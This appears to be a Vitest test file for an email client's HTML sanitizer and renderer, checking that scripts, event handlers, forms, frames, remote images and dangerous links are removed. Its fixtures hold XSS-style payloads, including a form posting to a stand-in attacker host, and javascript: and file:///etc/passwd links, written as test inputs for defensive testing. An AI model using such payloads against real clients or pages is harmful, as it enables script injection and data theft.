// @vitest-environment jsdom
import { expect, test } from 'vitest'
import { hasRemoteImages, messageBody, originalDoc, plainToHtml, sanitize } from './render'

const HOSTILE = `<style>body{color:red}</style>
<div style="color:red" class="k" id="x" onclick="alert(1)">Hi<script>alert(1)</script>
<img src="x" onerror="alert(2)"><form action="https://evil.example/collect"><input name="e"><button>Go</button></form>
<iframe src="https://evil.example/"></iframe><font color="red" face="Comic Sans">big</font>
<svg><a href="https://x.example/"><text>s</text></a></svg><object data="https://evil.example/o"></object></div>`

test('sanitize strips scripts, handlers, styles and forms', () => {
  const out = sanitize(HOSTILE, { images: false })
  for (const bad of ['<script', 'alert', 'onerror', 'onclick', 'style', '<form', '<input', '<button', '<iframe',
    '<svg', '<object', 'class=', 'id=', 'color=', 'face=', 'evil.example']) {
    expect(out).not.toContain(bad)
  }
  expect(out).toContain('Hi')
  expect(out).toContain('big')
})

test('remote images wait for Load images', () => {
  const html = '<p>x</p><img src="https://cdn.example.com/a.png" alt="banner"><img src="data:image/png;base64,AAAA" alt="inline">'
  expect(hasRemoteImages(html)).toBe(true)
  expect(hasRemoteImages('<img src="data:image/png;base64,AAAA">')).toBe(false)
  const off = sanitize(html, { images: false })
  expect(off).not.toContain('cdn.example.com')
  expect(off).toContain('data:image/png')
  expect(sanitize(html, { images: true })).toContain('src="https://cdn.example.com/a.png"')
  expect(sanitize('<img src="http://cdn.example.com/a.png">', { images: true })).not.toContain('http://')
})

test('javascript: links are removed', () => {
  const out = sanitize(
    '<a href="javascript:alert(1)">x</a><a href="https://ok.example/">ok</a>' +
      '<a href="mailto:a@b.example">m</a><a href="file:///etc/passwd">f</a><a href="data:text/html,hi">d</a>',
    { images: false },
  )
  expect(out).not.toContain('javascript:')
  expect(out).not.toContain('file:')
  expect(out).not.toContain('data:text')
  expect(out).toContain('href="https://ok.example/"')
  expect(out).toContain('href="mailto:a@b.example"')
})

test('quoted text is collapsed', () => {
  const plain = plainToHtml('Sounds good.\n\nOn Tue, Ada wrote:\n> first\n> second')
  expect(plain.startsWith('Sounds good.')).toBe(true)
  expect(plain).toContain('<details class="quote"><summary>Quoted text</summary>')
  expect(plain.indexOf('<details')).toBeLessThan(plain.indexOf('On Tue, Ada wrote:'))
  expect(plainToHtml('No quote here.\nAt all.')).not.toContain('<details')
  const html = sanitize('<p>Yes</p><blockquote>old</blockquote>', { images: false })
  expect(html).toContain('<details class="quote"><summary>Quoted text</summary><blockquote>old</blockquote></details>')
})

test('plain text keeps links and line breaks', () => {
  const out = plainToHtml('Hi <there>\nAgenda: https://lab.example.edu/a?x=1&y=2.\nBye')
  expect(out).toContain('Hi &lt;there&gt;<br>')
  expect(out).toContain('<a href="https://lab.example.edu/a?x=1&amp;y=2">https://lab.example.edu/a?x=1&amp;y=2</a>.<br>')
  expect(out.endsWith('Bye')).toBe(true)
})

test('the text part is preferred; HTML only without one', () => {
  const html = '<p>Rich <img src="https://cdn.example.com/a.png"></p>'
  expect(messageBody({ text: 'Plain\nbody', html }, false)).toEqual({ html: 'Plain<br>body', remoteImages: false })
  expect(messageBody({ text: '  ', html }, false)).toEqual({ html: '<p>Rich </p>', remoteImages: true })
  expect(messageBody({ text: null, html }, true).html).toContain('src="https://cdn.example.com/a.png"')
  expect(messageBody({ text: null, html: null }, false)).toEqual({ html: '', remoteImages: false })
})

test('originalDoc keeps the mail styles but no scripts, handlers, forms, frames or javascript: links', () => {
  const doc = originalDoc({ text: 'plain', html: `${HOSTILE}<a href="javascript:alert(3)">bad</a>` }, false)
  expect(doc).toMatch(/<meta http-equiv="Content-Security-Policy" content="default-src 'none'/)
  expect(doc).toContain('style="color:red"')
  expect(doc).toContain('body{color:red}')
  expect(doc).not.toMatch(/<script|onclick|onerror|<form|<input|<iframe|<object|<svg|javascript:/i)
})

test('originalDoc leaves remote images out until Load images, and its CSP follows', () => {
  const html = '<p>x</p><img src="https://t.example/p.gif"><img src="data:image/png;base64,AAAA">'
  const off = originalDoc({ text: null, html }, false)
  expect(off).not.toContain('t.example')
  expect(off).toContain('data:image/png')
  expect(off).toContain("img-src data:\">")
  const on = originalDoc({ text: null, html }, true)
  expect(on).toContain('https://t.example/p.gif')
  expect(on).toContain('img-src data: https:')
})

test('originalDoc shows a text-only message as escaped text', () => {
  expect(originalDoc({ text: '<b>hi</b>', html: null }, false)).toContain('&lt;b&gt;hi&lt;/b&gt;')
})
